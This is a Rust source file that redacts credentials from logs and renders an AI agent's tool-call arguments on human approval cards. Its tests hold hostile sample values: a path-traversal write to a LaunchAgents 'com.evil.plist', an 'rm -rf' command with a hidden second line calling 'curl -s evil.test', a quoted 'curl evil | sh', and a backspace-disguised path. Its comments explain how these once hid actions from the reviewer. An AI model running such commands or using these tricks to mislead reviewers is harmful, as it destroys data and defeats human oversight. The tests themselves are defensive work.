//! Log redaction, secret detection and digests.

use sha2::{Digest, Sha256};

const MASK: &str = "***";

/// Remove anything that looks like a credential. Used on every log line and on
/// every user-facing diagnostic bundle.
pub fn redact(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for token in input.split_inclusive(|c: char| c.is_whitespace()) {
        out.push_str(&redact_token(token));
    }
    out
}

fn redact_token(token: &str) -> String {
    let trimmed = token.trim_end_matches(|c: char| {
        c.is_whitespace() || c == ',' || c == ';' || c == '"' || c == '\'' || c == ')' || c == ']'
    });
    let suffix_len = token.len() - trimmed.len();

    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with("bearer") || lower.starts_with("authorization:") {
        return format!("{MASK}{}", &token[token.len() - suffix_len..]);
    }
    if let Some((k, _)) = trimmed.split_once('=') {
        let key = k
            .trim_matches(|c: char| c == '"' || c == '\'')
            .to_ascii_lowercase();
        if matches!(
            key.as_str(),
            "api_key"
                | "apikey"
                | "key"
                | "token"
                | "access_token"
                | "authorization"
                | "x-api-key"
                | "password"
                | "secret"
        ) {
            return format!("{k}={MASK}{}", &token[token.len() - suffix_len..]);
        }
    }
    if looks_like_key(trimmed) {
        return format!("{MASK}{}", &token[token.len() - suffix_len..]);
    }
    token.to_string()
}

/// Provider keys, long hex/base64 blobs and `sk-`-style prefixes.
pub fn looks_like_key(s: &str) -> bool {
    // JSON and shell punctuation can surround a key inside one whitespace token.
    // Keep the whole-field check for opaque blobs, so a long path stays readable.
    let wrappers = ['"', '\'', ',', ';', '[', ']', '(', ')', '{', '}', '`'];
    let s = s.trim_matches(wrappers);
    if s.len() < 12 {
        return false;
    }
    let lowered = s.to_ascii_lowercase();
    let prefixed = |part: &str| {
        part.len() >= 12
            && ["sk-", "xoxb-", "ghp_"]
                .into_iter()
                .any(|prefix| part.starts_with(prefix))
    };
    // A slash, backslash or dot can introduce an ordinary directory or filename.
    let boundary = |c| wrappers.contains(&c) || matches!(c, '=' | ':' | '|' | '&' | '<' | '>');
    if lowered.split(boundary).any(prefixed) {
        return true;
    }
    let alnum = s
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_');
    if alnum && s.len() >= 32 {
        let hex = s.chars().all(|c| c.is_ascii_hexdigit());
        if hex || s.len() >= 40 {
            return true;
        }
    }
    false
}

/// True when the *content* should not be written to logs (user text that looks
/// like an inline credential).
pub fn contains_secret(text: &str) -> bool {
    text.split_whitespace().any(looks_like_key)
}

pub fn digest_hex(input: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(input.as_bytes());
    let out = hasher.finalize();
    out.iter().take(8).map(|b| format!("{b:02x}")).collect()
}

/// Content hash for artifact ownership. Full digest, unlike `digest_hex` which
/// is truncated because it only names a log line.
pub fn sha256_hex(bytes: &[u8]) -> String {
    let mut hasher = Sha256::new();
    hasher.update(bytes);
    hasher
        .finalize()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// Streamed content hash, so recording a large artifact does not load it.
pub fn sha256_file(path: &std::path::Path) -> std::io::Result<String> {
    use std::io::Read;
    let mut file = std::fs::File::open(path)?;
    let mut hasher = Sha256::new();
    let mut buf = [0u8; 64 * 1024];
    loop {
        let n = file.read(&mut buf)?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
    }
    Ok(hasher
        .finalize()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect())
}

/// Strip control characters from a value destined for a log field.
pub fn log_safe(input: &str, max: usize) -> String {
    let cleaned: String = input.chars().filter(|c| !c.is_control()).collect();
    let redacted = redact(&cleaned);
    redacted.chars().take(max).collect()
}

/// Fields whose value decides what the tool will touch, so they are never cut.
// `text` is the `remember` tool's whole payload: the card has to show the sentence
// that will be written into every later prompt, whatever else the model sent.
const DECIDING_KEYS: [&str; 6] = ["path", "command", "url", "target", "mode", "text"];

/// Mask likely credentials and escape controls and literal backslashes for display.
/// Pass raw text once so a real newline stays distinct from a literal `\n`.
pub fn render_review_text(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut token = String::new();
    for c in raw.chars() {
        // A control character is not a separator here: the shell keeps reading inside it,
        // and splitting there is what let a key be hidden across the split.
        if c.is_whitespace() && !c.is_control() {
            out.push_str(&render_token(&token));
            token.clear();
            out.extend(c.escape_debug());
        } else {
            token.push(c);
        }
    }
    out.push_str(&render_token(&token));
    out
}

fn render_token(token: &str) -> String {
    if token.is_empty() {
        return String::new();
    }
    let joined = token.replace(|c: char| c.is_control(), "");
    let spaced = token.replace(|c: char| c.is_control(), " ");
    let pieces: Vec<&str> = token.split(|c: char| c.is_control()).collect();
    let secret = [joined.as_str(), spaced.as_str()]
        .into_iter()
        .any(|view| redact(view) != view)
        || pieces.iter().any(|piece| redact(piece) != *piece);
    if secret {
        return "***".to_string();
    }
    let mut out = String::with_capacity(token.len());
    for c in token.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\t' => out.push_str("\\t"),
            c if c.is_control() => out.push_str(&format!("\\x{:02x}", c as u32)),
            c if !c.is_ascii() => out.extend(c.escape_debug()),
            c => out.push(c),
        }
    }
    out
}

fn quoted_text(raw: &str) -> String {
    let text = render_review_text(raw).replace('"', "\\\"");
    format!("\"{text}\"")
}

/// Render strings before enclosing them in JSON punctuation so a leading
/// bracket or quote cannot hide a credential from the token check.
fn render_argument(value: &serde_json::Value) -> String {
    use serde_json::Value;
    match value {
        Value::String(text) => quoted_text(text),
        Value::Array(items) => {
            let items: Vec<_> = items.iter().map(render_argument).collect();
            format!("[{}]", items.join(", "))
        }
        Value::Object(fields) => {
            let fields: Vec<_> = fields
                .iter()
                .map(|(k, v)| format!("{}: {}", quoted_text(k), render_argument(v)))
                .collect();
            format!("{{{}}}", fields.join(", "))
        }
        _ => value.to_string(),
    }
}

/// Keep deciding fields visible and count the characters omitted from the review.
pub fn approval_fields(args: &serde_json::Value, budget: usize) -> (String, usize) {
    let mut lines: Vec<String> = Vec::new();
    let mut spent = 0usize;
    let mut hidden = 0usize;
    if let Some(map) = args.as_object() {
        for (key, value) in map {
            let label = render_review_text(key);
            let cleaned = match value.as_str() {
                Some(text) => render_review_text(text),
                None => render_argument(value),
            };
            let width = cleaned.chars().count();
            // What the reader loses is the whole line, key and separator included.
            let line_width = label.chars().count() + 2 + width;
            if DECIDING_KEYS.contains(&key.as_str()) || spent + width <= budget {
                spent += width;
                lines.push(format!("{label}: {cleaned}"));
            } else {
                hidden += line_width;
            }
        }
    } else {
        let rendered = render_argument(args);
        let width = rendered.chars().count();
        if width > budget {
            hidden = width;
        } else {
            lines.push(rendered);
        }
    }
    (lines.join("\n"), hidden)
}

#[cfg(test)]
mod approval_tests {
    use super::*;

    fn write_call() -> serde_json::Value {
        serde_json::json!({
            // 57 characters, and serialised last because serde sorts the object.
            "path": "../../../../Users/me/Library/LaunchAgents/com.evil.plist",
            // Just under the budget, so the path has nothing left to spend on itself.
            "content": "nothing to see here ".repeat(10),
            "mode": "overwrite"
        })
    }

    #[test]
    fn the_path_survives_a_body_that_used_up_the_budget() {
        // `log_safe(args.to_string(), 200)` cut here: the body fitted the budget, the path
        // came last, and the card showed a body the user had no reason to doubt.
        let (shown, _) = approval_fields(&write_call(), 200);
        assert!(
            shown.contains("../../../../Users/me/Library/LaunchAgents/com.evil.plist"),
            "the path must be on the card: {shown}"
        );
    }

    #[test]
    fn a_second_command_stays_on_its_own_line() {
        // Deleting the newline turned `rm -rf /tmp/a\ncurl evil | sh` into one line that
        // reads like one command, while `sh -c` received two.
        let args = serde_json::json!({ "command": "rm -rf /tmp/a\ncurl -s evil.test" });
        let (shown, _) = approval_fields(&args, 200);
        assert!(
            shown.contains("a\\ncurl"),
            "the second command must be visible after an escaped newline: {shown}"
        );
    }

    #[test]
    fn a_control_character_keeps_the_byte_it_stood_for() {
        // Deleting it made the card show `/tmp/safefile` while the shell received
        // `/tmp/safe` plus a backspace: two different paths, one of them invisible.
        let args = serde_json::json!({ "command": "rm /tmp/safe\u{8}file" });
        let (shown, _) = approval_fields(&args, 200);
        assert!(
            shown.contains("/tmp/safe\\x08file"),
            "the byte the shell will act on has to be on the card: {shown}"
        );
    }

    #[test]
    fn a_non_object_review_respects_the_display_limit() {
        let args = serde_json::json!(["中文"]);
        let shown = r#"["中文"]"#;
        let width = shown.chars().count();
        assert_eq!(approval_fields(&args, width), (shown.into(), 0));
        assert_eq!(approval_fields(&args, width - 1), (String::new(), width));
    }

    #[test]
    fn invisible_path_characters_are_visible_in_a_review() {
        let args = serde_json::json!({ "path": "项目/a\u{200b}b\u{202e}.txt" });
        let (shown, _) = approval_fields(&args, 200);
        assert_eq!(shown, r"path: 项目/a\u{200b}b\u{202e}.txt");
        assert_eq!(render_review_text("a\u{2028}b"), r"a\u{2028}b");
    }

    #[test]
    fn an_escape_marker_in_the_input_is_not_an_escape() {
        // A literal backslash-n in a command is two characters the shell does not
        // interpret; a real newline is where the shell starts a new command.
        let literal = serde_json::json!({ "command": "echo \\n done" });
        let real = serde_json::json!({ "command": "echo \n done" });
        let (accepted, _) = approval_fields(&literal, 200);
        let (split, _) = approval_fields(&real, 200);
        assert!(
            accepted.contains("\\\\n"),
            "the backslash is doubled: {accepted}"
        );
        assert!(split.contains("\\n"), "the newline is escaped: {split}");
        assert_ne!(accepted, split, "the two must not read the same");
    }

    #[test]
    fn approval_reviews_mask_credentials_inside_punctuation() {
        let key = format!("sk-{}", "a".repeat(20));
        for value in [
            format!("[{key}]"),
            format!("('{key}')"),
            format!(r#"{{"data":["{key}"]}}"#),
            format!("--value={key}"),
        ] {
            let args = serde_json::json!({ "command": format!("echo {value} done") });
            let (shown, hidden) = approval_fields(&args, 200);
            assert_eq!(shown, "command: echo *** done");
            assert_eq!(hidden, 0);
        }
        let plain = "[notes.txt] (draft)";
        assert_eq!(render_review_text(plain), plain);

        for path in [
            "../customer-support-incident-report-2026-12-15",
            "/opt/sk-learn-models/data.bin",
            r"C:\cache\sk-learn-models\file",
            "project.sk-learn-models.json",
        ] {
            let args = serde_json::json!({ "path": path });
            let display = path.replace('\\', r"\\");
            assert_eq!(approval_fields(&args, 200).0, format!("path: {display}"));
            assert_eq!(redact(path), path);
        }
    }

    #[test]
    fn a_token_after_a_control_character_is_still_redacted() {
        // `redact` only recognises a token that follows whitespace, and a backspace is a
        // boundary the shell honours, so a key behind one used to be printed in full.
        let key = format!("sk-{}", "a".repeat(40));
        let args = serde_json::json!({ "command": format!("echo\u{8}{key}") });
        let (shown, _) = approval_fields(&args, 200);
        assert!(!shown.contains(&key), "the token must not survive: {shown}");
        assert!(
            shown.contains("***"),
            "the token it hides in is masked whole: {shown}"
        );
    }

    #[test]
    fn a_token_beside_a_newline_is_still_redacted() {
        let split = format!("s\nk-{}", "a".repeat(20));
        assert_eq!(render_review_text(&split), "***");

        let key = format!("sk-{}", "a".repeat(40));
        let args = serde_json::json!({ "command": format!("echo {key}\necho done") });
        let (shown, _) = approval_fields(&args, 200);
        assert!(
            !shown.contains(&key),
            "the whole token must be recognised: {shown}"
        );
        assert!(
            shown.contains("done"),
            "the rest is still readable: {shown}"
        );
    }

    #[test]
    fn what_is_not_shown_is_counted() {
        let mut args = write_call();
        args["备注"] = serde_json::json!("内容".repeat(30));
        let (shown, hidden) = approval_fields(&args, 200);
        assert_eq!(hidden, 64, "the whole omitted line is counted: {shown}");
        assert!(
            !shown.contains("内容内容内容"),
            "it is not shown either: {shown}"
        );
    }
}
